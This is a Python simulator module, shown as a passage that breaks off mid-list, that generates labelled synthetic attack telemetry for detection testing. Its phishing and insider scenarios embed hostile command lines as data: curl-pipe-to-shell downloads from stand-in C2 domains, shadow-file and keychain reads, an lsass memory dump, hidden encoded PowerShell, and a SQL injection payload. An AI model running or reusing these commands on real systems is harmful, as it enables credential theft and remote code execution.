"""Correlated multi-step MITRE ATT&CK threat scenario generators."""

from __future__ import annotations

import hashlib
import random
from collections.abc import Mapping
from datetime import datetime, timedelta
from typing import TYPE_CHECKING, Any

from archsim.models import (
    ActorCategory,
    ArchitectureSpec,
    AssetType,
    LogSourceType,
    MockActor,
    SecurityEvent,
    Severity,
)
from archsim.simulator.baseline import _endpoint_meta
from archsim.simulator.context import TopologyContext

if TYPE_CHECKING:
    from archsim.llm_content import TelemetryPlan
    from archsim.simulator.dsl import CustomAttackScenario

_PHISH_SUBJECTS_BY_INDUSTRY: dict[str, str] = {
    "healthcare": "URGENT: Clinical Portal Credential Verification Required",
    "fintech": "URGENT: Wire Transfer Confirmation Required",
    "ecommerce": "URGENT: Supplier Settlement Confirmation Required",
}

_BLIND_HTTP_PROBES: tuple[tuple[str, str, int], ...] = (
    ("GET", "/wp-login.php", 404),
    ("GET", "/phpmyadmin/index.php", 404),
    ("GET", "/.git/config", 403),
    ("GET", "/cgi-bin/.%2e/bin/sh", 403),
    ("GET", "/jenkins/login", 404),
)

_ANOMALY_GEO_INFO: dict[str, tuple[str, int]] = {
    "RU": ("91.214.124.77", 6600),
    "DE": ("185.220.101.45", 8560),
    "BR": ("177.54.144.82", 18300),
    "US": ("104.244.72.115", 11050),
    "SG": ("103.21.244.33", 4670),
}

_CORPORATE_VICTIMS: tuple[str, ...] = (
    "j.kim", "s.park", "m.lee", "h.choi", "d.jung", "y.kang", "a.chen", "l.smith",
)


def _rfc1035_chunk_query(rng: random.Random, idx: int, base_domain: str) -> str:
    """Build a valid RFC 1035 domain query simulating base32-style DNS tunneling chunks."""
    alphabet = "abcdefghijklmnopqrstuvwxyz234567"
    lbl1 = "".join(rng.choice(alphabet) for _ in range(24))
    lbl2 = f"c{idx:02d}" + "".join(rng.choice(alphabet) for _ in range(12))
    fqdn = f"{lbl1}.{lbl2}.{base_domain}".lower()
    return fqdn[:253].strip(".")


def _build_probe_by_kind(
    kind: str,
    topo: TopologyContext,
    actor: MockActor,
    ts: datetime,
    corr_id: str,
    step_fn: Any,
    rng: random.Random,
    corp_domain: str,
    plan: TelemetryPlan,
) -> SecurityEvent | None:
    from archsim.llm_content import ComponentTelemetrySpec

    if kind == "http" and topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
        method, path, status = rng.choice(_BLIND_HTTP_PROBES)
        return _make_event(
            topo, actor, LogSourceType.HTTP_ACCESS, ts,
            corr_id, step_fn(), "Reconnaissance", "T1595",
            "blind_endpoint_probe", method.lower(), "failure", Severity.LOW,
            "10.10.1.10", "nginx", "web_app",
            {
                "http_method": method,
                "uri_path": path,
                "status_code": status,
                "user_agent": actor.user_agent,
                "probe_result": "NOT_FOUND_OR_DENIED",
            },
            preferred_asset_types=(
                AssetType.WEB_APP,
                AssetType.LOAD_BALANCER,
                AssetType.API_GATEWAY,
                AssetType.MICROSERVICE,
                AssetType.CDN,
                AssetType.WAF,
            ),
        )
    if kind == "waf" and topo.has_any_asset_type((AssetType.WAF, AssetType.CDN)):
        method, path, _ = rng.choice(_BLIND_HTTP_PROBES)
        return _make_event(
            topo, actor, LogSourceType.WAF, ts,
            corr_id, step_fn(), "Reconnaissance", "T1595",
            "blind_waf_probe", "block", "blocked", Severity.LOW,
            "10.10.1.5", "aws_waf", "edge_waf",
            {
                "http_method": method,
                "uri_path": path,
                "status_code": 403,
                "waf_rule_matched": "GenericMismatchScannerRule",
            },
            preferred_asset_types=(AssetType.WAF, AssetType.CDN),
        )
    if kind == "storage" and topo.has_any_log_source(LogSourceType.STORAGE_ACCESS):
        s3_comp, _, _, _ = topo.resolve_threat_target(
            LogSourceType.STORAGE_ACCESS,
            "aws_s3",
            "object_storage",
            "10.30.2.10",
            preferred_asset_types=(AssetType.OBJECT_STORAGE,),
        )
        s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
        return _make_event(
            topo, actor, LogSourceType.STORAGE_ACCESS, ts,
            corr_id, step_fn(), "Discovery", "T1526",
            "blind_storage_access_denied", "GetObject", "failure", Severity.LOW,
            "10.30.2.10", "aws_s3", "object_storage",
            {
                "bucket": s3_plan.storage_bucket,
                "object_key": "admin/backup_master.tar.gz.enc",
                "error_code": "AccessDenied",
            },
            preferred_asset_types=(AssetType.OBJECT_STORAGE,),
        )
    if kind == "db" and topo.has_any_log_source(LogSourceType.DB_AUDIT):
        db_comp, _, _, _ = topo.resolve_threat_target(
            LogSourceType.DB_AUDIT,
            "postgresql",
            "primary_db",
            "10.30.1.50",
            preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE, AssetType.CACHE),
        )
        if db_comp is not None and db_comp.type == AssetType.CACHE:
            return _make_event(
                topo, actor, LogSourceType.DB_AUDIT, ts,
                corr_id, step_fn(), "Credential Access", "T1110",
                "blind_cache_auth_failed", "auth", "failure", Severity.LOW,
                "10.40.1.20", "redis", db_comp.id,
                {"cache_engine": "redis", "command": "AUTH", "error_code": "WRONGPASS"},
                preferred_asset_types=(AssetType.CACHE,),
            )
        db_plan = (plan.components.get(db_comp.id) if db_comp else None) or ComponentTelemetrySpec()
        return _make_event(
            topo, actor, LogSourceType.DB_AUDIT, ts,
            corr_id, step_fn(), "Discovery", "T1087",
            "blind_db_table_probe", "select", "failure", Severity.LOW,
            "10.40.1.50", "postgresql", "primary_db",
            {
                "database": db_plan.db_name,
                "table": "sys_admin_secrets",
                "sql_statement": "SELECT * FROM sys_admin_secrets LIMIT 1;",
                "rows_returned": 0,
                "error_code": "42P01",
            },
            preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE),
        )
    if kind == "k8s" and topo.has_any_log_source(LogSourceType.K8S_AUDIT):
        return _make_event(
            topo, actor, LogSourceType.K8S_AUDIT, ts,
            corr_id, step_fn(), "Discovery", "T1526",
            "blind_k8s_forbidden", "list:secrets", "failure", Severity.LOW,
            "10.30.0.10", "aws_eks", "k8s_cluster",
            {"verb": "list", "resource": "secrets", "namespace": "kube-system", "response_code": 403, "error_code": "Forbidden"},
            preferred_asset_types=(AssetType.KUBERNETES,),
        )
    if kind == "iam" and topo.has_any_log_source(LogSourceType.IAM_AUDIT):
        return _make_event(
            topo, actor, LogSourceType.IAM_AUDIT, ts,
            corr_id, step_fn(), "Discovery", "T1087.004",
            "blind_iam_access_denied", "iam:ListUsers", "failure", Severity.LOW,
            "10.60.0.10", "aws_iam", "cloud_iam",
            {"error_code": "AccessDenied", "region": "ap-northeast-2"},
            preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
        )
    if kind == "dns" and (topo.has_any_log_source(LogSourceType.DNS_QUERY) or topo.has_any_log_source(LogSourceType.EDR_DNS)):
        dns_src = LogSourceType.DNS_QUERY if topo.has_any_log_source(LogSourceType.DNS_QUERY) else LogSourceType.EDR_DNS
        return _make_event(
            topo, actor, dns_src, ts,
            corr_id, step_fn(), "Reconnaissance", "T1590",
            "blind_dns_nxdomain", "resolve", "failure", Severity.LOW,
            "10.20.0.53", "route53", "corp_dns",
            {"query_name": f"legacy-jenkins.{corp_domain}", "query_type": "A", "rcode": "NXDOMAIN"},
            preferred_asset_types=(AssetType.DNS, AssetType.EDR, AssetType.WORKSTATION),
        )
    if kind == "generic" and topo.spec.components:
        comp = topo.spec.components[0]
        src = comp.log_sources[0] if comp.log_sources else LogSourceType.HTTP_ACCESS
        return _make_event(
            topo, actor, src, ts,
            corr_id, step_fn(), "Reconnaissance", "T1595",
            "blind_generic_access_denied", "probe", "failure", Severity.LOW,
            comp.ip_address or "10.30.0.10", comp.vendor, comp.id,
            {"error_code": "AccessDenied", "status_code": 403},
            preferred_asset_types=(comp.type,),
        )
    return None


def _emit_blind_probe(
    topo: TopologyContext,
    actor: MockActor,
    ts: datetime,
    corr_id: str,
    step_fn: Any,
    scenario: str,
    rng: random.Random,
    corp_domain: str,
    plan: TelemetryPlan,
) -> list[SecurityEvent]:
    """Emit realistic 404/403/AccessDenied probe targeting an actually present component."""
    order = (
        ("http", "waf", "storage", "db", "k8s", "iam", "dns", "generic")
        if actor.category == ActorCategory.EXTERNAL_ATTACKER
        else ("dns", "k8s", "storage", "db", "iam", "http", "waf", "generic")
    )
    for kind in order:
        ev = _build_probe_by_kind(kind, topo, actor, ts, corr_id, step_fn, rng, corp_domain, plan)
        if ev is not None:
            ev.labels["is_blind_probe"] = True
            ev.labels["attempted_scenario"] = scenario
            return [ev]
    return []


def _make_event(
    topo: TopologyContext,
    actor: MockActor,
    source: LogSourceType,
    ts: datetime,
    correlation_id: str,
    step: int,
    tactic: str,
    technique: str,
    event_type: str,
    action: str,
    outcome: Any,
    severity: Severity,
    fallback_dst_ip: str,
    fallback_vendor: str,
    fallback_comp: str,
    details: dict[str, Any],
    dst_ip_override: str | None = None,
    src_ip_override: str | None = None,
    username_override: str | None = None,
    preferred_asset_types: tuple[AssetType, ...] = (),
) -> SecurityEvent:
    comp, vendor, dst_comp, resolved_ip = topo.resolve_threat_target(
        source,
        fallback_vendor,
        fallback_comp,
        fallback_dst_ip,
        preferred_asset_types=preferred_asset_types,
    )
    dst_ip = dst_ip_override if dst_ip_override is not None else resolved_ip
    ep_meta = _endpoint_meta(actor) if source.value.startswith("edr_") else {}
    enriched_details = {**details, **ep_meta, **topo.component_context_details(comp)}
    eid = hashlib.sha256(f"{correlation_id}:{step}:{ts.isoformat()}".encode()).hexdigest()[:20]
    return SecurityEvent(
        event_id=eid,
        timestamp=ts,
        log_source=source,
        vendor=vendor,
        event_type=event_type,
        action=action,
        outcome=outcome,
        severity=severity,
        actor_id=actor.actor_id,
        actor_category=actor.category,
        username=username_override or actor.username,
        src_ip=src_ip_override or actor.source_ip,
        dst_ip=dst_ip,
        dst_component=dst_comp,
        hostname=actor.endpoint.hostname if actor.endpoint else None,
        edr_agent_id=actor.endpoint.edr_agent_id if actor.endpoint else None,
        details=enriched_details,
        correlation_id=correlation_id,
        labels={
            "is_malicious": True,
            "scenario_id": actor.assigned_scenario or "custom_threat",
            "mitre_tactic": tactic,
            "mitre_technique": technique,
            "kill_chain_step": step,
        },
    )


def _expand_custom_value(val: Any, replacements: dict[str, str]) -> Any:
    if isinstance(val, str):
        out = val
        for placeholder, actual in replacements.items():
            out = out.replace(placeholder, actual)
        return out
    if isinstance(val, list):
        return [_expand_custom_value(item, replacements) for item in val]
    return val


def generate_threat_chain(
    rng: random.Random,
    spec: ArchitectureSpec,
    actor: MockActor,
    start_ts: datetime,
    ctx: TopologyContext | None = None,
    telemetry_plan: TelemetryPlan | None = None,
    custom_scenarios: Mapping[str, CustomAttackScenario] | None = None,
) -> list[SecurityEvent]:
    from archsim.llm_content import ComponentTelemetrySpec, build_fallback_telemetry_plan

    plan = telemetry_plan or build_fallback_telemetry_plan(spec)
    domain = plan.domain
    topo = ctx or TopologyContext(spec, corporate_domain=domain.corporate_domain)
    scenario = actor.assigned_scenario or "web_exploit_and_bruteforce"
    corr_id = f"atk-{actor.actor_id}-{rng.randint(1000, 9999)}"
    events: list[SecurityEvent] = []
    step = 0

    def _next_step() -> int:
        nonlocal step
        step += 1
        return step

    custom_def = custom_scenarios.get(scenario) if custom_scenarios else None
    if custom_def is not None:
        cur_ts = start_ts
        default_svc = domain.service_names[0] if domain.service_names else "core-service"
        for st in custom_def.steps:
            cur_ts = cur_ts + timedelta(seconds=st.delay_seconds)
            if st.os_filter != "any" and actor.endpoint is not None and actor.endpoint.os_type != st.os_filter:
                continue
            if not topo.has_any_log_source(st.log_source):
                continue

            pref = tuple(st.preferred_asset_types)
            comp, _, _, _ = topo.resolve_threat_target(
                st.log_source,
                "custom_sensor",
                "custom_target",
                "10.30.0.10",
                preferred_asset_types=pref,
            )
            comp_plan = (plan.components.get(comp.id) if comp else None) or ComponentTelemetrySpec()
            replacements = {
                "{domain}": domain.corporate_domain,
                "{user}": actor.username,
                "{db_name}": comp_plan.db_name,
                "{bucket}": comp_plan.storage_bucket,
                "{namespace}": comp_plan.k8s_namespaces[0] if comp_plan.k8s_namespaces else "production",
                "{service}": default_svc,
            }
            details = {k: _expand_custom_value(v, replacements) for k, v in st.details.items()}
            if st.log_source.value.startswith("edr_") and actor.endpoint is None and "os_type" not in details:
                details["os_type"] = st.os_filter if st.os_filter != "any" else "linux"

            ev = _make_event(
                topo,
                actor,
                st.log_source,
                cur_ts,
                corr_id,
                _next_step(),
                st.mitre_tactic,
                st.mitre_technique,
                st.event_type,
                st.action,
                st.outcome,
                st.severity,
                "10.30.0.10",
                "custom_sensor",
                "custom_target",
                details,
                preferred_asset_types=pref,
            )
            ev.labels["is_custom_scenario"] = True
            events.append(ev)

    elif scenario == "web_exploit_and_bruteforce":
        # Step 1: Automated recon scan (only when HTTP surface exists)
        if topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            for idx, path in enumerate(("/.env", "/wp-admin/install.php", "/actuator/heapdump"), start=1):
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.HTTP_ACCESS, start_ts + timedelta(seconds=idx * 7),
                        corr_id, _next_step(), "Reconnaissance", "T1595",
                        "http_recon_scan", "get", "failure", Severity.LOW,
                        "10.10.1.10", "aws_alb", "public_alb",
                        {"http_method": "GET", "uri_path": path, "status_code": 404, "user_agent": actor.user_agent},
                        preferred_asset_types=(
                            AssetType.LOAD_BALANCER,
                            AssetType.WEB_APP,
                            AssetType.API_GATEWAY,
                            AssetType.MICROSERVICE,
                            AssetType.CDN,
                        ),
                    )
                )
        if rng.random() < 0.4:
            events.extend(
                _emit_blind_probe(
                    topo,
                    actor,
                    start_ts + timedelta(seconds=28),
                    corr_id,
                    _next_step,
                    scenario,
                    rng,
                    domain.corporate_domain,
                    plan,
                )
            )
        # Step 2: Credential stuffing attempts (only when IdP/AD exists)
        if topo.has_any_asset_type((AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY)):
            corp_dom = domain.corporate_domain
            target_users = (f"admin@{corp_dom}", f"finance@{corp_dom}", f"j.kim@{corp_dom}")
            for idx, target_user in enumerate(target_users, start=1):
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.IDP_AUTH, start_ts + timedelta(seconds=45 + idx * 4),
                        corr_id, _next_step(), "Credential Access", "T1110.004",
                        "credential_stuffing", "user_login", "failure", Severity.MEDIUM,
                        "10.10.2.20", "okta", "idp_sso",
                        {"target_username": target_user, "failure_reason": "LOCKED_OR_INVALID", "geo_country": actor.geo_country, "user_agent": actor.user_agent},
                        preferred_asset_types=(AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY),
                    )
                )
        # Step 3: SQLi & Path traversal exploit probe blocked by WAF or hitting HTTP surface
        if topo.has_any_asset_type((AssetType.WAF, AssetType.CDN)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.WAF, start_ts + timedelta(seconds=110),
                    corr_id, _next_step(), "Initial Access", "T1190",
                    "waf_sqli_detection", "block", "blocked", Severity.HIGH,
                    "10.10.1.5", "aws_waf", "edge_waf",
                    {
                        "http_method": "POST",
                        "uri_path": "/api/v1/login",
                        "payload_sample": "admin' UNION SELECT username,password_hash FROM users--",
                        "waf_rule_matched": "AWSManagedRulesSQLiRuleSet:SQLi_BODY",
                        "status_code": 403,
                    },
                    preferred_asset_types=(AssetType.WAF, AssetType.CDN),
                )
            )
        elif topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.HTTP_ACCESS, start_ts + timedelta(seconds=110),
                    corr_id, _next_step(), "Initial Access", "T1190",
                    "http_sqli_probe", "post", "failure", Severity.HIGH,
                    "10.10.1.10", "nginx", "public_alb",
                    {
                        "http_method": "POST",
                        "uri_path": "/api/v1/login",
                        "payload_sample": "admin' UNION SELECT username,password_hash FROM users--",
                        "status_code": 400,
                        "user_agent": actor.user_agent,
                    },
                    preferred_asset_types=(
                        AssetType.LOAD_BALANCER,
                        AssetType.WEB_APP,
                        AssetType.API_GATEWAY,
                        AssetType.MICROSERVICE,
                    ),
                )
            )

    elif scenario == "phishing_edr_c2":
        c2_domain = rng.choice(("cdn-telemetry-sync.xyz", "update-auth-cloud.top", "ms-office-cdn.cc"))
        c2_ip = f"185.{rng.randint(20, 220)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        phish_sender_ip = f"185.{rng.randint(20, 220)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"
        office_pid = rng.randint(2000, 9000)
        shell_pid = rng.randint(10000, 25000)
        disc_pid = rng.randint(25001, 40000)
        cred_pid = rng.randint(40001, 55000)
        attachment = "Invoice_2026_Urgent.xlsm" if os_type == "windows" else "Invoice_2026_Urgent.docm"

        # Step 1: Phishing email delivered from external sender IP (only when an Email Gateway exists)
        if topo.has_any_asset_type((AssetType.EMAIL_GATEWAY,)):
            subject = _PHISH_SUBJECTS_BY_INDUSTRY.get(
                domain.industry,
                "URGENT: Account Billing Confirmation Required",
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EMAIL_SECURITY, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1566.001",
                    "phishing_email_delivered", "deliver_suspicious", "alert", Severity.MEDIUM,
                    "10.10.5.25", "proofpoint", "email_gateway",
                    {
                        "sender": "billing-urgent@paym3nt-portal.xyz",
                        "recipient": actor.email or f"{actor.username}@{domain.corporate_domain}",
                        "subject": subject,
                        "attachment": attachment,
                        "spf": "softfail",
                    },
                    src_ip_override=phish_sender_ip,
                    preferred_asset_types=(AssetType.EMAIL_GATEWAY,),
                )
            )

        if os_type == "macos":
            exec_tech = "T1059.004"
            exec_details = {
                "parent_process": "Microsoft Excel",
                "process_name": "zsh",
                "command_line": f'zsh -c "curl -fsSL https://{c2_domain}/stage.sh | sh"',
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningSuspiciousShell",
            }
            disc_details = {
                "parent_process": "zsh",
                "process_name": "dscl",
                "command_line": "id && dscl . -list /Users",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1555.001"
            cred_event_type = "keychain_credential_dump"
            cred_details = {
                "parent_process": "zsh",
                "process_name": "security",
                "command_line": "security dump-keychain -d login.keychain-db",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "MacOSKeychainDumpAttempt",
            }
            c2_proc = "curl"
        elif os_type == "linux":
            exec_tech = "T1059.004"
            exec_details = {
                "parent_process": "soffice.bin",
                "process_name": "bash",
                "command_line": f'bash -c "curl -fsSL https://{c2_domain}/stage.sh | bash"',
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningSuspiciousShell",
            }
            disc_details = {
                "parent_process": "bash",
                "process_name": "id",
                "command_line": "id && cat /etc/passwd",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1003.008"
            cred_event_type = "etc_shadow_credential_access"
            cred_details = {
                "parent_process": "bash",
                "process_name": "cat",
                "command_line": "cat /etc/shadow",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "EtcShadowCredentialAccess",
            }
            c2_proc = "curl"
        else:
            exec_tech = "T1059.001"
            exec_details = {
                "parent_process": "EXCEL.EXE",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningEncodedPowerShell",
            }
            disc_details = {
                "parent_process": "powershell.exe",
                "process_name": "whoami.exe",
                "command_line": "whoami.exe /all && nltest /domain_trusts",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1003.001"
            cred_event_type = "lsass_credential_dump"
            cred_details = {
                "parent_process": "powershell.exe",
                "process_name": "rundll32.exe",
                "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\debug.dmp full",
                "target_process": "lsass.exe",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "CredentialDumpViaComsvcsMiniDump",
            }
            c2_proc = "powershell.exe"

        if topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
            # Step 2: Office spawns suspicious shell (EDR Process)
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Execution", exec_tech,
                    "suspicious_process_creation", "process_start", "alert", Severity.HIGH,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    exec_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )
            # Step 3: Account / host discovery
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=140),
                    corr_id, _next_step(), "Discovery", "T1087",
                    "host_discovery_command", "process_start", "alert", Severity.MEDIUM,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    disc_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )
            # Step 4: OS-specific credential access attempt
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=210),
                    corr_id, _next_step(), "Credential Access", cred_tech,
                    cred_event_type, "process_access", "alert", Severity.CRITICAL,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    cred_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )
            # Step 5: C2 DNS lookup & outbound beacon
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_DNS, start_ts + timedelta(seconds=245),
                    corr_id, _next_step(), "Command and Control", "T1071.001",
                    "suspicious_dns_lookup", "resolve", "alert", Severity.HIGH,
                    "10.10.0.53", "crowdstrike_falcon", "corp_edr",
                    {"query_name": c2_domain, "query_type": "A", "resolved_ip": c2_ip, "process_name": c2_proc},
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_NETWORK, start_ts + timedelta(seconds=255),
                    corr_id, _next_step(), "Command and Control", "T1071.001",
                    "c2_https_beacon", "tcp_connect", "alert", Severity.CRITICAL,
                    c2_ip, "crowdstrike_falcon", "corp_edr",
                    {"process_name": c2_proc, "dst_domain": c2_domain, "dst_port": 443, "bytes_out": 4820, "bytes_in": 19240, "beacon_interval_sec": 60},
                    dst_ip_override=c2_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )

    elif scenario == "insider_data_exfiltration":
        # Step 1: Off-hours privileged SSO login (only when IdP/AD exists)
        if topo.has_any_asset_type((AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY)):
            sso_app = domain.sso_apps[0] if domain.sso_apps else "AWS Production Console"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IDP_AUTH, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1078",
                    "anomalous_offhours_login", "user_login", "success", Severity.MEDIUM,
                    "10.10.2.20", "okta", "idp_sso",
                    {"app_name": sso_app, "off_hours_anomaly": True, "geo_country": actor.geo_country},
                    preferred_asset_types=(AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY),
                )
            )
        # Step 2: Unauthorized IAM privilege escalation (only when IAM/AD exists)
        if topo.has_any_asset_type((AssetType.IAM, AssetType.ACTIVE_DIRECTORY)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=65),
                    corr_id, _next_step(), "Persistence", "T1098",
                    "iam_privilege_escalation", "iam:AttachUserPolicy", "alert", Severity.HIGH,
                    "10.10.0.10", "aws_iam", "cloud_iam",
                    {"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess", "target_user": actor.username},
                    preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
                )
            )
        if events and rng.random() < 0.4:
            events.extend(
                _emit_blind_probe(
                    topo,
                    actor,
                    start_ts + timedelta(seconds=110),
                    corr_id,
                    _next_step,
                    scenario,
                    rng,
                    domain.corporate_domain,
                    plan,
                )
            )
        # Step 3: Bulk database sensitive query (only when a database or data warehouse exists)
        if topo.has_any_asset_type((AssetType.DATABASE, AssetType.DATA_WAREHOUSE)):
            db_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.DB_AUDIT,
                "postgresql",
                "primary_db",
                "10.30.1.50",
                preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE),
            )
            db_plan = (plan.components.get(db_comp.id) if db_comp else None) or ComponentTelemetrySpec()
            tbl = db_plan.db_read_queries[0][1] if db_plan.db_read_queries else "records"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.DB_AUDIT, start_ts + timedelta(seconds=150),
                    corr_id, _next_step(), "Collection", "T1530",
                    "bulk_sensitive_query", "select", "alert", Severity.HIGH,
                    "10.30.1.50", "postgresql", "primary_db",
                    {
                        "database": db_plan.db_name,
                        "table": tbl,
                        "sql_statement": f"SELECT * FROM {tbl};",
                        "rows_returned": 185420,
                        "duration_ms": 6420,
                    },
                    preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE),
                )
            )
        # Step 4: Mass object storage download (only when object storage exists)
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            s3_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.STORAGE_ACCESS,
                "aws_s3",
                "object_storage",
                "10.30.2.10",
                preferred_asset_types=(AssetType.OBJECT_STORAGE,),
            )
            s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=240),
                    corr_id, _next_step(), "Collection", "T1530",
                    "s3_mass_object_download", "GetObject", "alert", Severity.HIGH,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": s3_plan.storage_bucket, "objects_downloaded": 412, "bytes_transferred": 942_000_000},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )
        # Step 5: Archive creation & external exfil on EDR endpoint (only when EDR/Workstation exists)
        if topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
            os_type = actor.endpoint.os_type if actor.endpoint else "windows"
            exfil_stem = f"export_{domain.industry}_2026"
            if os_type == "macos":
                exfil_path = f"/Users/{actor.username}/Downloads/{exfil_stem}.tar.gz"
            elif os_type == "linux":
                exfil_path = f"/home/{actor.username}/tmp/{exfil_stem}.tar.gz"
            else:
                exfil_path = f"C:\\Users\\{actor.username}\\Downloads\\{exfil_stem}.7z"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=310),
                    corr_id, _next_step(), "Exfiltration", "T1048",
                    "suspicious_archive_exfil", "file_write", "alert", Severity.CRITICAL,
                    "198.51.100.77", "crowdstrike_falcon", "corp_edr",
                    {"file_path": exfil_path, "file_size_bytes": 418_000_000, "upload_destination": "mega.nz"},
                    dst_ip_override="198.51.100.77",
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )
        # Safety net if none of the optional assets were present in a minimal spec
        if not events and topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.HTTP_ACCESS, start_ts,
                    corr_id, _next_step(), "Exfiltration", "T1567",
                    "suspicious_bulk_export", "get", "alert", Severity.HIGH,
                    "10.10.1.10", "nginx", "web_app",
                    {"http_method": "GET", "uri_path": "/api/v1/export?limit=100000", "status_code": 200, "bytes_sent": 450_000_000},
                    preferred_asset_types=(AssetType.WEB_APP, AssetType.API_GATEWAY, AssetType.MICROSERVICE, AssetType.LOAD_BALANCER),
                )
            )

    elif scenario == "compromised_workload_k8s_secrets":
        k8s_comp, _, _, _ = topo.resolve_threat_target(
            LogSourceType.K8S_AUDIT,
            "aws_eks",
            "k8s_cluster",
            "10.40.0.1",
            preferred_asset_types=(AssetType.KUBERNETES,),
        )
        k8s_plan = (plan.components.get(k8s_comp.id) if k8s_comp else None) or ComponentTelemetrySpec()
        target_ns = k8s_plan.k8s_namespaces[0] if k8s_plan.k8s_namespaces else "production"
        svc_name = domain.service_names[0] if domain.service_names else "app-api"

        # Step 1: Cluster-wide Kubernetes secrets listing
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts,
                    corr_id, _next_step(), "Credential Access", "T1552.007",
                    "k8s_secrets_enumeration", "list:secrets", "alert", Severity.HIGH,
                    "10.40.0.1", "aws_eks", "k8s_cluster",
                    {"verb": "list", "resource": "secrets", "namespace": "*", "response_code": 200, "secret_count": 47},
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )
        if events and rng.random() < 0.4:
            events.extend(
                _emit_blind_probe(
                    topo,
                    actor,
                    start_ts + timedelta(seconds=20),
                    corr_id,
                    _next_step,
                    scenario,
                    rng,
                    domain.corporate_domain,
                    plan,
                )
            )
        # Step 2: Secrets Manager bulk read or IAM credential enumeration
        if topo.has_any_asset_type((AssetType.SECRETS_MANAGER,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=40),
                    corr_id, _next_step(), "Credential Access", "T1552.007",
                    "secrets_manager_bulk_read", "secretsmanager:GetSecretValue", "alert", Severity.HIGH,
                    "10.40.0.10", "aws_secretsmanager", "secrets_vault",
                    {
                        "secret_ids_accessed": [
                            f"prod/{svc_name}/db_master",
                            f"prod/{svc_name}/api_key",
